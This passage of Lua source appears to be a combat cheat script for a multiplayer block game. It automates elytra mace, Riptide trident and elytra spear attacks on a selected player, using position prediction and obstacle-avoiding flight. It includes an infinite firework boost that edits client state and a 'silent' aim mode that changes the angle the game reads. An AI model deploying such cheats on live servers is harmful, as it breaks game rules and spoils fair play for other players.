local def = defOf(it)
return def and def.kind == "firework"
end))
end


local function chainLook(yaw, pitch)
if K.elyMode == "Camera" then
Controller.yaw = yaw
Controller.pitch = pitch
else
silentLook(yaw, pitch)
end
end

local function chainFire(tick)
if K.elyBoost == "Inf Firework Boost" then
local state = Controller.state
if not state or not state.gliding then return false end
state.rocketTicks = K.ROCKET_TICKS or 36
EL.lastFirework = tick
return true
end
local fireworkSlot = getFireworkSlot()
if not fireworkSlot then return false end
local previous = Hands.inv.selected
if previous ~= fireworkSlot then
u116_queue.select = fireworkSlot
K.pendingRestore = {slot = previous, tick = tick + 1}
end
u116_queue.uses = (u116_queue.uses or 0) + 1
EL.lastFirework = tick
return true
end

local function resetChainCycle()
EL.rockets = 0
EL.aimRockets = 0
EL.phase = "launch"
EL.flipTick = nil
EL.swapTick = nil
EL.detourBoosts = 0
EL.plan = nil
EL.avoidUntil = nil
end


local NAV = {
body = 0.9,
halfWidth = 0.4,
probe = 9,
replan = 2,
yaws = {25, -25, 45, -45, 70, -70, 95, -95},
pitches = {0, 30, 55},
backYaws = {135, -135, 180},
}
function NAV.roofed(from, height)
return World.blockRay(from, Vector3.new(0, 1, 0), height, {"Solid"}) ~= nil
end



NAV.up = Vector3.new(0, 1, 0)

function NAV.rayClear(from, to)
local delta = to - from
if delta.Magnitude < 0.05 then return true end
local hit = World.blockRay(from, delta.Unit, delta.Magnitude, {"Solid"})
return hit == nil or hit.dist >= delta.Magnitude - 0.05
end

function NAV.corridorClear(from, to)
local delta = to - from
if delta.Magnitude < 0.05 then return true end
local side = delta:Cross(NAV.up)
side = side.Magnitude > 1e-3 and side.Unit * NAV.halfWidth or Vector3.new(NAV.halfWidth, 0, 0)
return NAV.rayClear(from, to)
and NAV.rayClear(from + side, to + side)
and NAV.rayClear(from - side, to - side)
and NAV.rayClear(from + NAV.up * 0.6, to + NAV.up * 0.6)
and NAV.rayClear(from - NAV.up * 0.5, to - NAV.up * 0.5)
end

function NAV.dirFrom(yaw, pitch)
local flat = math.cos(pitch)
return Vector3.new(-math.sin(yaw) * flat, math.sin(pitch), -math.cos(yaw) * flat)
end

function NAV.yawPitch(dir)
return math.atan2(-dir.X, -dir.Z), math.asin(math.clamp(dir.Y, -0.999, 0.999))
end

function NAV.findRoute(from, goal)
if NAV.corridorClear(from, goal) then
return {mode = "direct"}
end
local baseYaw = NAV.yawPitch((goal - from).Unit)
local best, bestScore = nil, math.huge
for _, pitchDeg in ipairs(NAV.pitches) do
for _, yawDeg in ipairs(NAV.yaws) do
local yaw, pitch = baseYaw + math.rad(yawDeg), math.rad(pitchDeg)
local point = from + NAV.dirFrom(yaw, pitch) * NAV.probe
-- [PERF] the score does not depend on the rays, so candidates that cannot beat the best one skip the raycasts
local score = (goal - point).Magnitude + math.abs(yawDeg) * 0.05 + pitchDeg * 0.03
local side = yawDeg > 0 and 1 or -1
if EL.navSide and side ~= EL.navSide then score = score + 6 end
if score < bestScore and NAV.corridorClear(from, point) and NAV.rayClear(point, goal) then
best, bestScore = {mode = "around", yaw = yaw, pitch = pitch, side = side}, score
end
end
end
if best then
EL.navSide = best.side
return best
end
local farthest, room = nil, 0
local tries = {0}
for _, v in ipairs(NAV.yaws) do table.insert(tries, v) end
for _, v in ipairs(NAV.backYaws) do table.insert(tries, v) end
for _, yawDeg in ipairs(tries) do
local yaw, pitch = baseYaw + math.rad(yawDeg), math.rad(45)
local dir = NAV.dirFrom(yaw, pitch)
local hit = World.blockRay(from, dir, 20, {"Solid"})
local free = hit and hit.dist or 20
if math.abs(yawDeg) >= 95 then free = free + 1 end
if free > room then
farthest, room = {mode = "back", yaw = yaw, pitch = pitch}, free
end
end
return farthest or {mode = "back", yaw = baseYaw + math.pi, pitch = math.rad(60)}
end

function NAV.openClimbYaw(from, wanted, pitch)
if NAV.roofed(from, 3) then return nil end
for _, yawDeg in ipairs({0, 30, -30, 60, -60, 100, -100, 140, -140, 180}) do
local yaw = wanted + math.rad(yawDeg)
if NAV.corridorClear(from, from + NAV.dirFrom(yaw, pitch) * NAV.probe) then return yaw end
end
return nil
end

function NAV.wallAhead(state, from, targetDist)
local speed = state.vel.Magnitude
if speed < 0.2 then return nil end
local hit = World.blockRay(from, state.vel.Unit, math.max(3, speed * 7), {"Solid"})
if not hit or not hit.normal or hit.normal.Y > 0.5 or hit.dist >= targetDist then return nil end
return hit
end

local carts_ely = carts.ely

function K.elyStop()
K.elyTarget = nil
resetChainCycle()
EL.feet = nil
EL.trackTick = nil
EL.vel = Vector3.new(0, 0, 0)
if carts_ely and carts_ely.btn then carts_ely.btn.Text = "ELY MACE" end
end

local function onElytraChainTick(state)
if not K.elyTarget then return end
if not state or not isAlive() or not u116_queue then
if not isAlive() then K.elyStop() end
return
end
local target = findTargetById(K.elyTarget)
if not target then
K.elyStop()
return
end
if Hands.using then return end
local tick = Controller.tickCount
if EL.feet and EL.trackTick and tick > EL.trackTick then
EL.vel = EL.vel:Lerp((target.feet - EL.feet) / (tick - EL.trackTick), 0.5)
end
EL.feet, EL.trackTick = target.feet, tick
if getBestMaceSlot(tonumber(state.fallDistance) or 0) == nil then return end
if EL.mark ~= K.lastSmashTick then
EL.mark = K.lastSmashTick
EL.stuck = 0
if K.elyType == "Once" then
K.elyStop()
return
end
resetChainCycle()
end
if state.onGround and EL.phase ~= "launch" then resetChainCycle() end
if tick - K.lastSmashTick < 4 then return end


if EL.lastPhase ~= EL.phase then
EL.lastPhase = EL.phase
EL.phaseTick = tick
Log("INFO", "elytra mace: " .. EL.phase)
end
local limit = ({launch = 80, climb = 100, flip = 60, aim = 400, strike = 160})[EL.phase] or 200
if tick - EL.phaseTick > limit then
EL.stuck = EL.stuck + 1
Log("WARN", "elytra mace: stuck in " .. EL.phase .. ", restarting the cycle (" .. EL.stuck .. ")")
if EL.stuck >= 4 then
K.elyStop()
notify("Elytra Mace", "Stopped: it could not get to the player")
return
end
resetChainCycle()
EL.lastPhase = nil
return
end
if K.elyType == "Once" and tick - EL.startTick > 700 then
K.elyStop()
notify("Elytra Mace", "Stopped: no hit after 35 seconds")
return
end

local dx, dz = target.feet.X - state.pos.X, target.feet.Z - state.pos.Z
local hdist = math.sqrt(dx * dx + dz * dz)
local height = state.pos.Y - target.feet.Y
local dist3 = math.sqrt(hdist * hdist + height * height)
local predicted = target.feet + Vector3.new(EL.vel.X, 0, EL.vel.Z) * math.clamp(dist3 / 2, 0, 15)
local headYaw = math.atan2(-(predicted.X - state.pos.X), -(predicted.Z - state.pos.Z))
local aimYaw, aimPitch = headYaw, 0
local eye = Controller.eye()
if eye then
local _, ay, ap = getBestAimPointAndAngles(eye, {feet = predicted, width = target.width, height = target.height})
aimYaw, aimPitch = ay, ap
end
local chest = Hands.inv.armor and Hands.inv.armor.chest
local wearingElytra = chest ~= nil and chest.id == "elytra"
local rocketActive = (state.rocketTicks or 0) > 0

local body = state.pos + Vector3.new(0, NAV.body, 0)

if EL.phase == "launch" then
if not wearingElytra then
if not state.gliding then swapChestArmor(true, false) end
return
end
local launchYaw = NAV.openClimbYaw(body, headYaw, math.rad(70))
if state.gliding then
chainLook(launchYaw or headYaw, math.rad(70))
EL.phase = "climb"
return
end
if not launchYaw then
EL.blockedTicks = (EL.blockedTicks or 0) + 1
if EL.blockedTicks > 60 then
K.elyStop()
notify("Elytra Mace", "Stopped: no open space to launch, step out from under the roof")
end
return
end
EL.blockedTicks = 0
chainLook(launchYaw, math.rad(70))
if tick - EL.lastJump >= 6 then
pulseJump()
EL.lastJump = tick
end
return
end

if EL.phase == "climb" then
if not state.gliding then
EL.phase = "launch"
return
end
local climbYaw = NAV.openClimbYaw(body, headYaw, EL.climbPitch)
if climbYaw then
chainLook(climbYaw, EL.climbPitch)
elseif height >= 4 then
EL.phase = "flip"
EL.flipTick = nil
return
else
local way = NAV.findRoute(body, predicted + Vector3.new(0, 6, 0))
if way.mode ~= "direct" then chainLook(way.yaw, way.pitch) else chainLook(headYaw, EL.climbPitch) end
end
local spent = EL.rockets >= EL.maxRockets
if not rocketActive and not spent and state.vel.Y < 0.5 and tick - EL.lastFirework >= 8 then
if chainFire(tick) then EL.rockets = EL.rockets + 1 end
end
if height >= EL.height or (spent and not rocketActive and state.vel.Y <= 0) then
EL.phase = "flip"
EL.flipTick = nil
end
return
end

if EL.phase == "flip" then
if not EL.flipTick then
if swapChestArmor(false, false) then EL.flipTick = tick end
return
end
if tick - EL.flipTick >= 5 and swapChestArmor(true, false) then
EL.phase = "aim"
end
return
end

local goal = predicted + Vector3.new(0, (target.height or 1.8) * 0.5, 0)
if not EL.plan or tick - EL.planTick >= NAV.replan then
EL.plan, EL.planTick = NAV.findRoute(body, goal), tick
end
local plan = EL.plan
local wall = state.gliding and NAV.wallAhead(state, body, (goal - body).Magnitude)
if wall then
local away = (wall.normal + Vector3.new(0, 0.7, 0)).Unit
EL.avoidYaw, EL.avoidPitch = NAV.yawPitch(away)
EL.avoidUntil = tick + 6
if K.elyBoost == "Inf Firework Boost" then state.rocketTicks = 0 end
end
local avoiding = EL.avoidUntil ~= nil and tick < EL.avoidUntil
if avoiding then
aimYaw, aimPitch = EL.avoidYaw, EL.avoidPitch
elseif plan.mode ~= "direct" then
aimYaw, aimPitch = plan.yaw, plan.pitch
end
local open = plan.mode == "direct" and not avoiding

if EL.phase == "aim" then
chainLook(aimYaw, aimPitch)
if not wearingElytra then
swapChestArmor(true, false)
return
end
if not state.gliding then
if tick - EL.lastJump >= 4 then
pulseJump()
EL.lastJump = tick
end
return
end
if not rocketActive and not avoiding and tick - EL.lastFirework >= 8 then
if EL.aimRockets < EL.aimRocketsMax then
if chainFire(tick) then EL.aimRockets = EL.aimRockets + 1 end
elseif not open and (EL.detourBoosts or 0) < 3 then
if chainFire(tick) then EL.detourBoosts = (EL.detourBoosts or 0) + 1 end
end
end
if open and dist3 <= EL.swapRange then EL.phase = "strike" end
return
end

chainLook(aimYaw, aimPitch)
if not open or dist3 > EL.swapRange + 12 then
EL.phase = "aim"
return
end
if state.gliding and wearingElytra and not rocketActive and EL.aimRockets < EL.aimRocketsMax and tick - EL.lastFirework >= 8 then
if chainFire(tick) then EL.aimRockets = EL.aimRockets + 1 end
end
if wearingElytra and swapChestArmor(false, false) then EL.swapTick = tick end
if state.gliding and EL.swapTick and tick - EL.swapTick >= 6 then
state.gliding = false
EL.swapTick = nil
end
end

function K.elyStart()
if not isAlive() then return end
local target = getClosestTarget(EL.pickRange, EL.pickCone, true)
if not target or not target.model then
notify("Elytra Mace", "Look at a player first")
return
end
local missing = {}
local hasMace = false
for i = 1, 9 do
local item = hotbarAt(i)
if type(item) == "table" and item.id == "mace" then hasMace = true end
end
if not hasMace then table.insert(missing, "mace (hotbar)") end
if K.elyBoost ~= "Inf Firework Boost" and not getFireworkSlot() then table.insert(missing, "fireworks (hotbar)") end
local worn = Hands.inv.armor and Hands.inv.armor.chest
if not (worn and worn.id == "elytra") and not findAnySlot(function(it) return it.id == "elytra" end) then
table.insert(missing, "elytra")
end
if #missing > 0 then
notify("Elytra Mace", "Missing: " .. table.concat(missing, ", "))
return
end
if NAV.roofed(target.feet + Vector3.new(0, target.height or 1.8, 0), 4) then
notify("Elytra Mace", "That player is under a roof")
return
end
local myPos = Controller.state and Controller.state.pos
if not myPos or NAV.roofed(myPos + Vector3.new(0, 1.9, 0), 4) then
notify("Elytra Mace", "There is a roof above you")
return
end
K.elyStop()
if K.tmStop then K.tmStop() end
if K.spearStop then K.spearStop(nil, true) end
EL.blockedTicks = 0
EL.navSide = nil
K.elyTarget = target.id
EL.mark = K.lastSmashTick
EL.startTick = Controller.tickCount
EL.lastPhase = nil
EL.stuck = 0
resetChainCycle()
if carts_ely and carts_ely.btn then carts_ely.btn.Text = "ELY: ON" end
end

function K.elyToggle()
if K.elyTarget then K.elyStop() else K.elyStart() end
end

table.insert(Controller.beforeTick, math.min(2, #Controller.beforeTick + 1), K.guard("Elytra Mace", onElytraChainTick))
Log("INFO", "feature registered: Elytra Mace")


do
local TM = {
charge = 11,
pickRange = 60,
pickCone = 20,
maxFlat = 45,
maxAbove = 10,
maxTargetSpeed = 1.2,
sky = 8,
targetSky = 3,
minHeight = 4,
}
local job = nil

local function setButton(text)
local cart = carts.trident
if cart and cart.btn then cart.btn.Text = text end
end

local function findTrident()
local best, bestLevel = nil, 0
for i = 1, 9 do
local item = hotbarAt(i)
if type(item) == "table" and item.id == "trident" then
local level = maceEnch(item, "riptide")
if level > bestLevel then best, bestLevel = i, level end
end
end
return best, bestLevel
end

local function look(yaw, pitch)
if K.tmMethod == "Camera" then
Controller.yaw = yaw
Controller.pitch = pitch
else
silentLook(yaw, pitch)
end
end

local function anglesOf(dir)
return math.atan2(-dir.X, -dir.Z), math.asin(math.clamp(dir.Y, -0.999, 0.999))
end

local function blocked(from, to)
local delta = to - from
if delta.Magnitude < 0.05 then return false end
local hit = World.blockRay(from, delta.Unit, delta.Magnitude, {"Solid"})
return hit ~= nil and hit.dist < delta.Magnitude - 0.05
end

local function roofed(from, height)
return World.blockRay(from, Vector3.new(0, 1, 0), height, {"Solid"}) ~= nil
end

local function pathClear(eye, feetPos, target, aimFeet)
local centre = aimFeet + Vector3.new(0, target.height * 0.5, 0)
local head = aimFeet + Vector3.new(0, target.height - 0.15, 0)
if blocked(eye, centre) and blocked(eye, head) then return false end
if blocked(feetPos + Vector3.new(0, 0.3, 0), centre) then return false end
return not roofed(head, TM.targetSky)
end

local function solveDive(from, target, targetVel, myVel, speed)
local centre = target.feet + Vector3.new(0, target.height * 0.6, 0)
local flat = Vector3.new(targetVel.X, 0, targetVel.Z)
for t = 1, 40 do
local lead = flat * math.min(t, 12)
local need = (centre + lead - from) / t + Vector3.new(0, 0.04 * t, 0) - myVel
if need.Magnitude <= speed then
return need.Unit, target.feet + lead
end
end
local lead = flat * 12
return (centre + lead - from).Unit, target.feet + lead
end

local function release()
Input.setVirtual("use", false)
if job then job.chargeAt = nil end
end

local function charged(tick, slot)
if Hands.inv.selected ~= slot then
if Hands.using then pcall(Hands.stopUsing, false) end
u116_queue.select = slot
job.chargeAt = nil
return false
end
job.chargeAt = job.chargeAt or tick
Input.setVirtual("use", true)
return tick - job.chargeAt >= TM.charge
end

function K.tmStop(reason, immediate)
if not job then return end
local previous = job.prevSlot
release()
job = nil
K.tmTarget = nil
if Hands.using then pcall(Hands.stopUsing, false) end
if previous and u116_queue then
if immediate then
if Hands.inv.selected ~= previous then u116_queue.select = previous end
K.pendingRestore = nil
else
K.pendingRestore = {slot = previous, tick = Controller.tickCount + 1}
end
end
setButton("TRIDENT MACE")
if reason then notify("Trident Mace", reason) end
end

local function setPhase(phase, tick)
job.phase = phase
job.since = tick
end

local function fail(reason, tick)
release()
job.fails = job.fails + 1
if K.tmMode == "Once" or job.fails >= 3 then
K.tmStop(reason)
return
end
setPhase("wait", tick)
end

local function onTridentTick(state)
if not job then return end
if not state or not isAlive() or not u116_queue then K.tmStop() return end
if not (carts.trident and carts.trident.on) then K.tmStop() return end
local target = findTargetById(job.id)
if not target or (target.model and target.model:GetAttribute("Alive") == false) then
K.tmStop("Target is gone")
return
end
local tick = Controller.tickCount
if job.feet and tick > job.trackTick then
job.vel = job.vel:Lerp((target.feet - job.feet) / (tick - job.trackTick), 0.5)
end
job.feet, job.trackTick = target.feet, tick
local eye = Controller.eye()
if not eye then return end
local slot, level = findTrident()
if not slot then K.tmStop("No Riptide trident in hotbar") return end
if getBestMaceSlot(tonumber(state.fallDistance) or 0) == nil then K.tmStop("No mace in hotbar") return end

local offset = target.feet - state.pos
local flat = Vector3.new(offset.X, 0, offset.Z).Magnitude
local headYaw = math.atan2(-offset.X, -offset.Z)
if flat > TM.maxFlat or offset.Y > TM.maxAbove then
K.tmStop("Target is out of range")
return
end

if job.phase == "wait" then
if tick - job.since >= 10 then setPhase("up", tick) end
return
end

if job.phase == "up" then
if roofed(eye, TM.sky) then fail("There is a roof above you", tick) return end
if job.vel.Magnitude > TM.maxTargetSpeed then
release()
if tick - job.since > 100 then fail("Target is moving too fast", tick) end
return
end
look(headYaw, math.rad(89))
if charged(tick, slot) then
release()
job.startY = state.pos.Y
job.launchTick = tick
setPhase("rise", tick)
elseif tick - job.since > 60 then
fail("Could not charge the trident", tick)
end
return
end

local speed = 0.75 * (1 + level)

if job.phase == "rise" then
local age = tick - job.launchTick
if age <= 2 then
look(headYaw, math.rad(89))
return
end
if age == 6 and state.pos.Y - job.startY < 1.5 then
fail("Riptide did not launch (it may need water or rain)", tick)
return
end
local dir, aimFeet = solveDive(eye, target, job.vel, state.vel, speed)
look(anglesOf(dir))
if age < 6 then return end
local ready = charged(tick, slot)
local height = state.pos.Y - target.feet.Y
if ready and state.vel.Y <= 0.35 then
if height >= TM.minHeight and pathClear(eye, state.pos, target, aimFeet) then
release()
job.diveDir = dir
job.diveTick = tick
setPhase("dive", tick)
return
end
end
if state.onGround or state.vel.Y < -0.9 or age > 80 then
fail("Wall, roof or height check failed", tick)
end
return
end

if job.phase == "dive" then
local age = tick - job.diveTick
local aimDir = getBestAimPointAndAngles(eye, target)
if age <= 2 then
look(anglesOf(job.diveDir))
else
look(anglesOf(aimDir))
end
local dist = World.rayBox(eye, aimDir, target.feet, target.height, 0, target.width)
if dist and dist <= K.MACE_REACH and not blocked(eye, eye + aimDir * dist) then
if Hands.using then pcall(Hands.stopUsing, false) end
queueMaceSmash(target)
if K.lastSmashTick ~= job.hitMark then
job.hitMark = K.lastSmashTick
job.fails = 0
setPhase("done", tick)
end
return
end
if age > 6 and (state.onGround or state.inWater) or age > 60 then
fail("Missed the dive", tick)
end
return
end

if job.phase == "done" then
if K.tmMode == "Once" then
K.tmStop()
elseif tick - job.since >= 4 then
setPhase("up", tick)
end
end
end

function K.tmStart()
if job then K.tmStop() return end
if not isAlive() or K.elyTarget or K.spearTarget then return end
if xbowJob or shieldJob or gapJob or clutchJob or webJob or maceJob or pearlJob or K.sideJob() then return end
if not queueReady("Trident Mace") then return end
local eye = Controller.eye()
if not eye then return end
local target = getClosestTarget(TM.pickRange, TM.pickCone, false)
if not target or not target.model then
notify("Trident Mace", "Look at a player first (no wall between you)")
return
end
if not findTrident() then notify("Trident Mace", "Put a Riptide trident in your hotbar") return end
local hasMace = false
for i = 1, 9 do
local item = hotbarAt(i)
if type(item) == "table" and item.id == "mace" then hasMace = true end
end
if not hasMace then notify("Trident Mace", "Put a mace in your hotbar") return end
if roofed(eye, TM.sky) then notify("Trident Mace", "There is a roof above you") return end
local tick = Controller.tickCount
job = {
id = target.id,
prevSlot = Hands.inv.selected,
phase = "up",
since = tick,
fails = 0,
feet = nil,
trackTick = tick,
vel = Vector3.new(0, 0, 0),
hitMark = K.lastSmashTick,
}
K.tmTarget = target.id
setButton("TRIDENT: ON")
end

table.insert(Controller.beforeTick, math.min(2, #Controller.beforeTick + 1), K.guard("Trident Mace", onTridentTick))
Log("INFO", "feature registered: Trident Mace")
end



K.lungeBusy = false

local function findSpearSlot()
local best, bestLunge = nil, -1
for i = 1, 9 do
local item = hotbarAt(i)
local def = item and defOf(item)
if def and def.kind == "spear" then
local ok, lunge = pcall(Items.ench, item, "lunge")
lunge = ok and tonumber(lunge) or 0
if lunge > bestLunge then best, bestLunge = i, lunge end
end
end
return best
end

function K.startLunge()
if K.lungeBusy or not isAlive() then return end
if xbowJob or shieldJob or gapJob or clutchJob or webJob or maceJob or pearlJob or K.sideJob() then return end
local spearSlot = findSpearSlot()
local windSlot = findHotbarSlot(function(it) return it.id == "wind_charge" end)
if not spearSlot or not windSlot then
notify("Spear Lunge", "Hotbar needs a spear and wind charges")
return
end
K.lungeBusy = true
local ok, err = pcall(function()
Hands.select(spearSlot)
Input.setVirtual("attack", true)
Input.setVirtual("attack", false)
task.wait(K.lungeSpeed)
Hands.select(windSlot)
end)
pcall(Input.setVirtual, "attack", false)
K.lungeBusy = false
if not ok then Log("ERROR", "lunge failed: " .. tostring(err)) end
end

-- ===== Elytra Spear (Combat tab > Elytra Spear) =====
-- Look at a player and tap the button (or press the key): you launch with the elytra, boost, fly out to the left of them,
-- come back and USE the spear (use button held, not a jab) at full speed, fly on to the right, turn back, use it again,
-- left, right, left... until they die or you stop it. No climb, no dive: every pass is level with the player.
-- The spear's damage grows with your speed, which is why every pass is made while gliding with a firework boost.
-- K.spearMode   "Use Rockets" (fireworks from the hotbar) or "Infinite Rockets" (the built-in infinite boost)
-- K.spearMethod "Camlock" (the camera turns onto the player) or "Angle" (the camera stays, only the aim the game reads changes)
do
local SP = {
-- ---- tuning (speed is in blocks per tick, 20 ticks = 1 second) ----
REACH = 4.5,            -- jab reach in blocks, measured to the player's hitbox
LEAD_TICKS = 1,         -- jabs start this many ticks of flight early so they land on arrival
TURN_DIST = 12,         -- blocks past the player before the turn back (the right / left leg)
SIDE_DIST = 12,         -- blocks to the left of the player the first run starts from
SIDE_MAX_TICKS = 60,    -- the first side leg ends after this long even if SIDE_DIST was not reached
COMMIT_DIST = 3,        -- closer than this the heading is frozen so the pass goes through the player instead of circling them
JAB_COOLDOWN = 3,       -- ticks between two jabs
MIN_JAB_SPEED = 0.7,    -- no jab below this speed, it would do almost no damage
AWAY_MAX_TICKS = 70,    -- turn back after this long even if TURN_DIST was not reached
TURN_MAX_TICKS = 80,    -- ticks the turn back may take before a fresh pass is started
PICK_RANGE = 200,
PICK_CONE = 20,
MAX_DIST = 160,
NO_JAB_TICKS = 800,     -- stops when nothing was jabbed for 40 seconds
NO_FIREWORK_TICKS = 40, -- stops when fireworks are needed but none are left
-- ---- state ----
phase = "launch",
lastPhase = nil,
phaseTick = 0,
lastYaw = 0,
lastPitch = 0,
lastJab = -100,
lastFirework = -100,
lastJump = -100,
jabs = 0,
stuck = 0,
noFireworks = 0,
blocked = 0,
closing = false,
holding = false,
lastUseClick = -100,
axis = Vector3.new(1, 0, 0),
turnTick = 0,
awayTick = 0,
awayYaw = 0,
plan = nil,
planTick = 0,
avoidUntil = nil,
avoidYaw = 0,
avoidPitch = 0,
feet = nil,
trackTick = nil,
vel = Vector3.new(0, 0, 0),
slot = nil,
prevSlot = nil,
startTick = 0,
}
K.spearTarget = nil

local cart = carts.spear

function SP.look(yaw, pitch)
if K.spearMethod == "Angle" then
silentLook(yaw, pitch)
else
Controller.yaw = yaw
Controller.pitch = pitch
end
end

function SP.resetCycle(tick)
SP.useRelease()
SP.phase = "launch"
SP.lastPhase = nil
SP.phaseTick = tick or Controller.tickCount
SP.plan, SP.planTick = nil, 0
SP.avoidUntil = nil
SP.closing = false
SP.blocked = 0
SP.noFireworks = 0
end

function SP.spearSlot()
local current = SP.slot
if current then
local item = hotbarAt(current)
local def = item and defOf(item)
if def and def.kind == "spear" then return current end
end
SP.slot = findSpearSlot()
return SP.slot
end

-- puts the spear in your hand through the game's own select queue; true once it is the selected slot
function SP.equip(slot)
if not slot or not u116_queue then return false end
if Hands.inv.selected == slot then return true end
if u116_queue.select == nil and not K.pendingRestore then u116_queue.select = slot end
return false
end

-- true while nothing else (firework use, armor swap, slot restore) is busy in the hands queue
function SP.handsFree()
return u116_queue ~= nil and u116_queue.select == nil and (tonumber(u116_queue.uses) or 0) == 0 and K.pendingRestore == nil
end

function SP.boost(state, tick, spearSlot)
if not state.gliding then return end
if (tonumber(state.rocketTicks) or 0) > 0 and K.spearMode ~= "Infinite Rockets" then return end
if K.spearMode == "Infinite Rockets" then
if (tonumber(state.rocketTicks) or 0) < 6 then state.rocketTicks = K.ROCKET_TICKS or 36 end
return
end
if tick - SP.lastFirework < 8 or not SP.handsFree() then return end
local fireworkSlot = getFireworkSlot()
if not fireworkSlot then
SP.noFireworks = SP.noFireworks + 1
return
end
SP.noFireworks = 0
SP.useRelease()
local previous = Hands.inv.selected
if previous ~= fireworkSlot then
u116_queue.select = fireworkSlot
K.pendingRestore = {slot = spearSlot or previous, tick = tick + 1}
end
u116_queue.uses = (u116_queue.uses or 0) + 1
SP.lastFirework = tick
end

-- the spear is USED, not jabbed: the use button stays held while you fly through the player
function SP.useHold(tick, slot)
pcall(Input.setVirtual, "attack", false)
pcall(Input.setVirtual, "use", true)
if not SP.holding then
SP.holding = true
local u = Hands.using
Log("INFO", "elytra spear: use held, Hands.using=" .. tostring(type(u) == "table" and u.kind or u))
end
-- the game's own use click (same queue the firework uses): starts the spear's use, and restarts it when a hit ended it
if u116_queue and Hands.using == nil and tick - SP.lastUseClick >= 4 and Hands.inv.selected == slot
and u116_queue.select == nil and (tonumber(u116_queue.uses) or 0) == 0 and (tonumber(u116_queue.attacks) or 0) == 0 then
u116_queue.uses = 1
SP.lastUseClick = tick
end
end

function SP.useRelease()
if not SP.holding then return end
SP.holding = false
pcall(Input.setVirtual, "use", false)
pcall(function()
if Hands.using then Hands.stopUsing(false) end
end)
end

-- bookkeeping for the no-contact timeout
function SP.contact(tick)
SP.lastJab = tick
SP.jabs = SP.jabs + 1
SP.stuck = 0
end

function K.spearStop(reason, silent)
local was = K.spearTarget ~= nil
K.spearTarget = nil
SP.resetCycle()
SP.feet, SP.trackTick = nil, nil
SP.vel = Vector3.new(0, 0, 0)
if cart and cart.btn then cart.btn.Text = "ELY SPEAR" end
if was and u116_queue and SP.prevSlot and Hands.inv and Hands.inv.selected ~= SP.prevSlot and u116_queue.select == nil then
u116_queue.select = SP.prevSlot
end
SP.prevSlot = nil
if was and reason and not silent then notify("Elytra Spear", reason) end
end

local function targetWebbed(target)
if not target or type(target.feet) ~= "Vector3" then return false end
local ok, webbed = pcall(fullyWebbed, target.feet, (target.width or 0.6) / 2 * 0.98, target.height or 1.8)
return ok and webbed == true
end

-- walls in the flight path: a short turn away from them, the same way the elytra mace does it
function SP.steer(state, body, tick, limitDist)
local wall = NAV.wallAhead(state, body, limitDist)
if wall then
local away = (wall.normal + Vector3.new(0, 0.7, 0)).Unit
SP.avoidYaw, SP.avoidPitch = NAV.yawPitch(away)
SP.avoidUntil = tick + 6
end
return SP.avoidUntil ~= nil and tick < SP.avoidUntil
end

function SP.tick(state)
local id = K.spearTarget
if not id then return end
if not (cart and cart.on) then K.spearStop(nil, true) return end
if not isAlive() then K.spearStop(nil, true) return end
if not state or not u116_queue then return end
local target = findTargetById(id)
if not target then K.spearStop("Target is gone") return end
local model = target.model
if model then
local hp = model:GetAttribute("Health")
if (type(hp) == "number" and hp <= 0) or model:GetAttribute("Alive") == false then
K.spearStop("Target is down")
return
end
end
if Hands.using and not SP.holding then return end
local tick = Controller.tickCount

-- follow the target's own movement so the pass is aimed where they will be
if SP.feet and SP.trackTick and tick > SP.trackTick then
SP.vel = SP.vel:Lerp((target.feet - SP.feet) / (tick - SP.trackTick), 0.5)
end
SP.feet, SP.trackTick = target.feet, tick

local spearSlot = SP.spearSlot()
if not spearSlot then K.spearStop("The spear is gone from your hotbar") return end
SP.equip(spearSlot)

if tick - SP.lastJab > SP.NO_JAB_TICKS then K.spearStop("Stopped: no jab for 40 seconds") return end
if SP.noFireworks >= SP.NO_FIREWORK_TICKS and K.spearMode ~= "Infinite Rockets" then
K.spearStop("Stopped: out of fireworks")
return
end

if SP.lastPhase ~= SP.phase then
SP.lastPhase = SP.phase
SP.phaseTick = tick
Log("INFO", "elytra spear: " .. SP.phase)
end
local limit = ({launch = 100, side = 100})[SP.phase]
if limit and tick - SP.phaseTick > limit then
SP.stuck = SP.stuck + 1
Log("WARN", "elytra spear: stuck in " .. SP.phase .. ", restarting (" .. SP.stuck .. ")")
if SP.stuck >= 4 then
K.spearStop("Stopped: it could not take off or reach the player")
return
end
SP.resetCycle(tick)
return
end

local pos = state.pos
local dx, dz = target.feet.X - pos.X, target.feet.Z - pos.Z
local hdist = math.sqrt(dx * dx + dz * dz)
local height = pos.Y - target.feet.Y
local dist3 = math.sqrt(hdist * hdist + height * height)
if dist3 > SP.MAX_DIST then K.spearStop("Stopped: the player is too far away") return end
local vel = state.vel or Vector3.new(0, 0, 0)
local speed = vel.Magnitude
local lead = math.clamp(dist3 / math.max(speed, 0.6), 0, 10)
local predicted = target.feet + Vector3.new(SP.vel.X, 0, SP.vel.Z) * lead
local headYaw = math.atan2(-(predicted.X - pos.X), -(predicted.Z - pos.Z))
local aimYaw, aimPitch = headYaw, 0
local eye = Controller.eye()
if eye then
local _, ay, ap = getBestAimPointAndAngles(eye, {feet = predicted, width = target.width, height = target.height})
aimYaw, aimPitch = ay, ap
end
local chest = Hands.inv.armor and Hands.inv.armor.chest
local wearingElytra = chest ~= nil and chest.id == "elytra"
local body = pos + Vector3.new(0, NAV.body, 0)

-- ---- launch: elytra on, jump, glide ----
if SP.phase == "launch" then
if not wearingElytra then
if not state.gliding then swapChestArmor(true, false) end
return
end
local launchYaw = NAV.openClimbYaw(body, headYaw, math.rad(70))
if state.gliding then
SP.look(launchYaw or headYaw, math.rad(70))
SP.axis = NAV.dirFrom(headYaw + math.pi / 2, 0)
SP.plan, SP.planTick = nil, 0
SP.phase = "side"
return
end
if not launchYaw then
SP.blocked = SP.blocked + 1
if SP.blocked > 60 then
K.spearStop("Stopped: no open space to take off, step out from under the roof")
end
return
end
SP.blocked = 0
SP.look(launchYaw, math.rad(70))
if tick - SP.lastJump >= 6 then
pulseJump()
SP.lastJump = tick
end
return
end

-- everything below happens in the air: a broken glide or a landing starts over from the launch
if state.onGround or not state.gliding or not wearingElytra then
SP.useRelease()
SP.phase = "launch"
return
end

-- the spear's use stays held for the whole flight so its windup never restarts
if Hands.inv.selected == spearSlot and SP.handsFree() then SP.useHold(tick, spearSlot) end

-- ---- side: fly out to the LEFT of the player, level with them, then come back for the first pass ----
if SP.phase == "side" then
local goal = predicted + SP.axis * SP.SIDE_DIST + Vector3.new(0, (target.height or 1.8) * 0.5 + 1, 0)
if not SP.plan or tick - SP.planTick >= NAV.replan then
